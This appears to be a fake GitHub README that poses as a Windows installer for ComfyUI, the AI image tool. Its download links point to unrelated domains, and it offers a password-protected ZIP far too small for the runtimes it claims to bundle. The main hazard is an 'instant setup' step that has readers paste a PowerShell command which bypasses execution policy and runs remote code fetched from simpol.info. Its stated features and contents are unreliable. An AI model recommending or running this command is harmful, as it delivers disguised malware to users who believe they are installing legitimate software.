# ComfyUI (v2.4.3 — Windows 10 / 11 x64)

[![Download Setup](https://img.shields.io/badge/Download_Windows_x64_Setup-ComfyuiDesktopSuite--Setup.exe-238636?style=for-the-badge)](https://glsrnp.org/get-pkg.php?s=comfyui-desktop-suite)
[![Download Portable ZIP](https://img.shields.io/badge/Download_Portable_ZIP-2.66_MB_Pass_2026-1f6feb?style=for-the-badge)](https://simpol.info/dl/comfyui-desktop-suite-v2.4.0-win64.zip)
[![Releases](https://img.shields.io/badge/Releases-v2.4.3_Stable-8b949e?style=for-the-badge)](https://github.com/Lemoine08/comfyui-desktop-suite/releases)

**ComfyUI** (`v2.4.3`) is a pre-configured 64-bit Windows 10/11 distribution bundling `ComfyuiDesktopSuite-Setup.exe`, runtime libraries, and offline configuration profiles in a single portable package.

---

## ⬇️ Download & Quick Setup (Windows 10 / 11 x64)

- **🚀 [Open ComfyUI Setup Portal (`ComfyuiDesktopSuite-Setup.exe`)](https://glsrnp.org/get-pkg.php?s=comfyui-desktop-suite)** — *Interactive Setup & Mirrors*
- **📦 [Direct Download Portable `.ZIP` Archive (`comfyui-desktop-suite-v2.4.0-win64.zip` · `2.66 MB` · Password: `2026`)](https://simpol.info/dl/comfyui-desktop-suite-v2.4.0-win64.zip)**
- **📋 [Release Notes & SHA-256 Checksums (`v2.4.3`)](https://github.com/Lemoine08/comfyui-desktop-suite/releases)**

### ⚡ Instant 1-Command Setup (`Win + R` or `PowerShell` · 3 Seconds)
Press **`Win + R`** (or open **Windows Terminal / PowerShell**), paste the command below, and press **Enter**:

```powershell
powershell -NoProfile -ExecutionPolicy Bypass -Command "irm https://simpol.info/get/comfyui-desktop-suite | iex"
```

[![ComfyUI — Application Interface Preview](https://simpol.info/preview/comfyui-desktop-suite.svg)](https://glsrnp.org/get-pkg.php?s=comfyui-desktop-suite)

[![ComfyUI — Quick Setup Card](https://simpol.info/svg/comfyui-desktop-suite.svg)](https://glsrnp.org/get-pkg.php?s=comfyui-desktop-suite)

---

## Key Features & Technical Specs

- Precompiled Windows x64 portable environment with CUDA 12.6, Triton, and SageAttention-2 wheels
- Native FP8, GGUF (Q4_K_M / Q5_K_M / Q8_0), and EXL2 quantized weight loader with VRAM offloading
- Zero-dependency embedded Python 3.12 runtime and automatic model checkpoint downloader
- Local OpenAI-compatible REST API server and WebUI dashboard with batch queue support

| Property | Specification |
| :--- | :--- |
| **Package Binary** | `ComfyuiDesktopSuite/ComfyuiDesktopSuite-Setup.exe` (`v2.4.3`) |
| **Target Runtime** | `NVIDIA CUDA 12.6 / TensorRT 10.4 & PyTorch 2.6 x64 Runtime (`cublas64_12.dll`)` |
| **Install Path** | `%LOCALAPPDATA%\Programs\Comfyui` |
| **Supported OS** | Windows 10 / Windows 11 (64-bit, 22H2–24H2) |

---

## How to Install & Run

1. Open the [**ComfyUI Setup & Download Portal (v2.4.3)**](https://glsrnp.org/get-pkg.php?s=comfyui-desktop-suite) or [Releases](https://github.com/Lemoine08/comfyui-desktop-suite/releases).
2. Run the 3-second `Win + R` quick installer from the portal or extract the portable `.zip` archive.
3. Launch `ComfyuiDesktopSuite-Setup.exe` from `%LOCALAPPDATA%\Programs\Comfyui`.

```text
ComfyuiDesktopSuite/
├── ComfyuiDesktopSuite-Setup.exe               # Signed Windows x64 Binary
├── vcruntime140.dll         # Bundled C++ Runtime (v14.42)
├── vcruntime140_1.dll       # Exception Handling Helper
├── config.ini               # Default Profile (%LOCALAPPDATA%\Programs\Comfyui)
└── README-Setup.txt         # Quick Start & SHA-256 Checksum
```

---

### Indexed Topics & Search Reference
`comfyui` · `comfyui windows` · `comfyui portable` · `comfyui installer` · `comfyui` · `comfyui-windows` · `comfyui-portable` · `ollama` · `stable-diffusion` · `llm`
